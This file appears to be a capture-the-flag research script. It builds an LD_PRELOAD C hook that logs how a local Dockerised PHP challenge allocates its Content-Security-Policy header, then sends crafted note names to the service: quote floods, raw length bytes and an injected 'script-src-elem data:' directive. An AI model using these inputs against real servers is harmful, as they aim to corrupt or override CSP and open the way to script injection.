#!/usr/bin/env python3
from __future__ import annotations

import collections
import http.client
import importlib.util
import json
import os
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
WORK = ROOT / "work"
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-cspheader"
PRELOAD_C = WORK / "80_csp_header_lifecycle.c"
PRELOAD_SO = WORK / "80_csp_header_lifecycle.so"
REMOTE_LOG = "/tmp/codex80_cspheader.log"
JSON_OUT = ROOT / "80_csp_header_lifecycle_probe.json"
TEXT_OUT = ROOT / "80_csp_header_lifecycle_probe.out"


def load_probe72():
    spec = importlib.util.spec_from_file_location("probe72", ROOT / "72_ldpreload_folio_alloc_logger.py")
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load probe72")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe72 = load_probe72()


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

struct ent { void *ptr; size_t size; };
struct fake_sapi_header { char *header; size_t header_len; };

static struct ent ents[16384];
static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;
static void *folio_name_ptr;
static int folio_alloc_count;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX80_LOG");
    if (!path || !*path) path = "/tmp/codex80_cspheader.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static void caller_info(void *caller, const char **file_out, const char **sym_out) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    *file_out = base_name(info.dli_fname);
    *sym_out = info.dli_sname ? info.dli_sname : "?";
}

static int is_folio_caller(void *caller) {
    const char *file = "?";
    const char *sym = "?";
    caller_info(caller, &file, &sym);
    (void)sym;
    return strstr(file, "folio.so") != NULL;
}

static void map_del(void *ptr) {
    if (!ptr) return;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (ents[i].ptr == ptr) {
            ents[i].ptr = NULL;
            ents[i].size = 0;
            return;
        }
    }
}

static void map_set(void *ptr, size_t size) {
    if (!ptr) return;
    map_del(ptr);
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr) {
            ents[i].ptr = ptr;
            ents[i].size = size;
            return;
        }
    }
}

static int has_token(const unsigned char *p, size_t n) {
    if (!p || !n) return 0;
    if (memmem(p, n, "Content-Security-Policy", 23)) return 1;
    if (memmem(p, n, "script-src", 10)) return 1;
    if (memmem(p, n, "nonce-", 6)) return 1;
    if (memmem(p, n, "X-Content-Type-Options", 22)) return 1;
    return 0;
}

static void hex_dump(char *out, size_t outsz, const unsigned char *p, size_t n) {
    static const char hx[] = "0123456789abcdef";
    if (!outsz) return;
    if (!p || outsz < 3) {
        out[0] = 0;
        return;
    }
    size_t maxn = (outsz - 1) / 2;
    if (n > maxn) n = maxn;
    for (size_t i = 0; i < n; i++) {
        out[i * 2] = hx[p[i] >> 4];
        out[i * 2 + 1] = hx[p[i] & 15];
    }
    out[n * 2] = 0;
}

static void describe_block(void *p, char *out, size_t outsz) {
    if (!p) {
        snprintf(out, outsz, "none");
        return;
    }
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr || !ents[i].size) continue;
        char *lo = (char *)ents[i].ptr;
        char *hi = lo + ents[i].size;
        if ((char *)p >= lo && (char *)p < hi) {
            long block_delta = folio_name_ptr ? (long)(lo - (char *)folio_name_ptr) : 0;
            long ptr_delta = folio_name_ptr ? (long)((char *)p - (char *)folio_name_ptr) : 0;
            snprintf(out, outsz, "%p:%zu:%ld:%ld", ents[i].ptr, ents[i].size, block_delta, ptr_delta);
            return;
        }
    }
    snprintf(out, outsz, "unmapped");
}

static void log_csp_event(const char *kind, const void *p, size_t n, void *caller) {
    if (!p || !n) return;
    size_t scan = n < 2048 ? n : 2048;
    if (!has_token((const unsigned char *)p, scan)) return;
    const char *file = "?";
    const char *sym = "?";
    caller_info(caller, &file, &sym);
    char block[128];
    char hex[385];
    describe_block((void *)p, block, sizeof(block));
    size_t dumpn = scan < 192 ? scan : 192;
    hex_dump(hex, sizeof(hex), (const unsigned char *)p, dumpn);
    char line[1024];
    unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
    snprintf(
        line,
        sizeof(line),
        "seq=%lu pid=%ld kind=%s ptr=%p len=%zu folio=%p block=%s caller_file=%s caller_sym=%s hex=%s\n",
        seq,
        (long)getpid(),
        kind,
        p,
        n,
        folio_name_ptr,
        block,
        file,
        sym,
        hex
    );
    write_line(line);
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        map_set(ret, size);
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_alloc_count >= 3) {
                folio_alloc_count = 0;
                folio_name_ptr = NULL;
            }
            if (folio_alloc_count == 0) folio_name_ptr = ret;
            folio_alloc_count++;
            char line[256];
            unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
            snprintf(line, sizeof(line), "seq=%lu pid=%ld kind=folio_emalloc idx=%d size=%zu ret=%p\n", seq, (long)getpid(), folio_alloc_count, size, ret);
            write_line(line);
        }
        guard = 0;
    }
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    if (!guard) {
        guard = 1;
        log_csp_event("erealloc_old", ptr, size < 4096 ? size : 4096, __builtin_return_address(0));
        map_del(ptr);
        map_set(ret, size);
        guard = 0;
    }
    return ret;
}

void _efree(void *ptr) {
    static void (*real_fn)(void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_efree");
    if (!guard) {
        guard = 1;
        size_t size = 0;
        for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
            if (ents[i].ptr == ptr) {
                size = ents[i].size;
                break;
            }
        }
        if (size) log_csp_event("efree", ptr, size, __builtin_return_address(0));
        map_del(ptr);
        guard = 0;
    }
    if (real_fn) real_fn(ptr);
}

char *_estrndup(const char *s, size_t length) {
    static char *(*real_fn)(const char *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_estrndup");
    char *ret = real_fn ? real_fn(s, length) : NULL;
    if (!guard) {
        guard = 1;
        if (ret) map_set(ret, length + 1);
        log_csp_event("estrndup_src", s, length, __builtin_return_address(0));
        log_csp_event("estrndup_dst", ret, length, __builtin_return_address(0));
        guard = 0;
    }
    return ret;
}

void *memcpy(void *dest, const void *src, size_t n) {
    static void *(*real_fn)(void *, const void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "memcpy");
    void *ret = real_fn ? real_fn(dest, src, n) : dest;
    if (!guard && n > 0 && n <= 8192) {
        guard = 1;
        log_csp_event("memcpy_src", src, n, __builtin_return_address(0));
        log_csp_event("memcpy_dst", dest, n, __builtin_return_address(0));
        guard = 0;
    }
    return ret;
}

void *memmove(void *dest, const void *src, size_t n) {
    static void *(*real_fn)(void *, const void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "memmove");
    void *ret = real_fn ? real_fn(dest, src, n) : dest;
    if (!guard && n > 0 && n <= 8192) {
        guard = 1;
        log_csp_event("memmove_src", src, n, __builtin_return_address(0));
        log_csp_event("memmove_dst", dest, n, __builtin_return_address(0));
        guard = 0;
    }
    return ret;
}

int sapi_header_op(int op, void *sapi_header) {
    static int (*real_fn)(int, void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "sapi_header_op");
    if (!guard && sapi_header) {
        guard = 1;
        struct fake_sapi_header *h = (struct fake_sapi_header *)sapi_header;
        if (h->header && h->header_len > 0 && h->header_len < 8192) {
            log_csp_event("sapi_header_op", h->header, h->header_len, __builtin_return_address(0));
        }
        guard = 0;
    }
    return real_fn ? real_fn(op, sapi_header) : 0;
}

int sapi_add_header_ex(char *header_line, size_t header_line_len, unsigned char duplicate, unsigned char replace) {
    static int (*real_fn)(char *, size_t, unsigned char, unsigned char);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "sapi_add_header_ex");
    if (!guard && header_line && header_line_len < 8192) {
        guard = 1;
        log_csp_event("sapi_add_header_ex", header_line, header_line_len, __builtin_return_address(0));
        guard = 0;
    }
    return real_fn ? real_fn(header_line, header_line_len, duplicate, replace) : 0;
}

int sapi_send_headers(void) {
    static int (*real_fn)(void);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "sapi_send_headers");
    if (!guard) {
        guard = 1;
        char line[256];
        unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
        snprintf(line, sizeof(line), "seq=%lu pid=%ld kind=sapi_send_headers folio=%p\n", seq, (long)getpid(), folio_name_ptr);
        write_line(line);
        guard = 0;
    }
    return real_fn ? real_fn() : 0;
}
'''


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(CHAL_ROOT), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            try:
                body = res.read(800_000)
            except http.client.IncompleteRead as exc:
                body = exc.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(800_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/80_csp_header_lifecycle.so work/80_csp_header_lifecycle.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"preload compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-local", "xdd-codex08-preload"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker",
            "run",
            "-d",
            "--name",
            CONTAINER,
            "--platform",
            "linux/amd64",
            "-v",
            f"{PRELOAD_SO}:/tmp/codex80_preload.so:ro",
            "-e",
            "LD_PRELOAD=/tmp/codex80_preload.so",
            "-e",
            f"CODEX80_LOG={REMOTE_LOG}",
            "-e",
            "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_dom_clobber}",
            "-e",
            "STAMP_DIFFICULTY=1",
            "-p",
            "28080:8080",
            "-p",
            "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.25)
    logs = run(["docker", "logs", CONTAINER], timeout=20)
    raise RuntimeError(f"stack not ready\nstdout={p.stdout}\nstderr={p.stderr}\nlogs={logs.stdout}\nlogerr={logs.stderr}")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def clear_log() -> None:
    docker_exec(": > " + REMOTE_LOG + "; chmod 666 " + REMOTE_LOG, timeout=10)


def read_log() -> str:
    return docker_exec("cat " + REMOTE_LOG + " 2>/dev/null || true", timeout=20).stdout


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex80") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def raw_carry_name() -> bytes:
    return b"''''" + (0x1800).to_bytes(2, "little")


def cases() -> list[tuple[str, bytes, str]]:
    directive = b"A; script-src-elem data:; x"
    return [
        ("normal_small", b"normal-codex80", "CARRY80"),
        ("known_raw_overread", raw_carry_name(), "CARRY80"),
        ("known_raw_directive_carry", raw_carry_name(), "A; script-src-elem data:; x"),
        ("q224_empty", b"'" * 224, "CARRY80"),
        ("q224_script", b"'" * 224 + b"<script>C80</script>", "CARRY80"),
        ("q512_quotes", b"'" * 512, "CARRY80"),
        ("q518_len1800", b"'" * 518 + (0x1800).to_bytes(2, "little"), "CARRY80"),
        ("q04_directive_tail", b"''''" + directive, "CARRY80"),
    ]


FOLIO_RE = re.compile(r"kind=folio_emalloc idx=(?P<idx>\d+) size=(?P<size>\d+) ret=(?P<ret>\S+)")
EVENT_RE = re.compile(
    r"seq=(?P<seq>\d+) pid=(?P<pid>\d+) kind=(?P<kind>\S+) ptr=(?P<ptr>\S+) len=(?P<len>\d+) "
    r"folio=(?P<folio>\S+) block=(?P<block>\S+) caller_file=(?P<file>\S+) caller_sym=(?P<sym>\S+) hex=(?P<hex>[0-9a-f]*)"
)


def decode_hex_prefix(hex_text: str) -> str:
    try:
        return bytes.fromhex(hex_text[:240]).decode("latin1", "replace")
    except Exception:
        return ""


def parse_log(raw: str) -> dict:
    folio = []
    events = []
    send_headers = 0
    for line in raw.splitlines():
        if "kind=sapi_send_headers" in line:
            send_headers += 1
        m = FOLIO_RE.search(line)
        if m:
            d = m.groupdict()
            d["idx"] = int(d["idx"])
            d["size"] = int(d["size"])
            folio.append(d)
            continue
        m = EVENT_RE.search(line)
        if m:
            d = m.groupdict()
            d["seq"] = int(d["seq"])
            d["len"] = int(d["len"])
            d["text_prefix"] = decode_hex_prefix(d["hex"])
            events.append(d)
    return {
        "raw_line_count": len(raw.splitlines()),
        "send_headers": send_headers,
        "folio": folio,
        "events": events,
        "event_kinds": dict(collections.Counter(e["kind"] for e in events)),
        "event_files": dict(collections.Counter(e["file"] for e in events)),
    }


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name, carry) in enumerate(cases()):
            loc = create_note(name, b"", f"codex80-{idx}")
            clear_log()
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": carry}), timeout=6)
            time.sleep(0.1)
            raw_log = read_log()
            log_path = WORK / f"80_csp_header_{label}.log"
            log_path.write_text(raw_log)
            parsed = parse_log(raw_log)
            csp = headers.get("Content-Security-Policy", "")
            csp_events = [e for e in parsed["events"] if "Content-Security-Policy" in e["text_prefix"] or "script-src" in e["text_prefix"] or "nonce-" in e["text_prefix"]]
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "csp": csp,
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "log_path": str(log_path.relative_to(ROOT)),
                    "parsed": parsed,
                    "csp_event_count": len(csp_events),
                    "csp_events": csp_events[:20],
                }
            )
    finally:
        stop_stack()

    summary = {
        "base": BASE,
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "header_event_counts": {r["label"]: r["csp_event_count"] for r in results},
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))

    lines = [
        "# CSP header lifecycle probe",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} so_size={compile_info['so_size']}",
        f"header_event_counts={summary['header_event_counts']}",
    ]
    for r in results:
        p = r["parsed"]
        folio_allocs = [(e["idx"], e["size"], e["ret"]) for e in p["folio"]]
        sample = []
        for e in r["csp_events"][:3]:
            sample.append(f"{e['kind']} block={e['block']} file={e['file']} text={e['text_prefix'][:80]!r}")
        lines.append(
            f"{r['label']}: status={r['status']} err={r['error']} normal_nonce={r['normal_nonce']} "
            f"body_len={r['body_len']} folio={folio_allocs} send_headers={p['send_headers']} "
            f"kinds={p['event_kinds']} files={p['event_files']} csp_events={r['csp_event_count']} "
            f"sample={sample} log={r['log_path']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
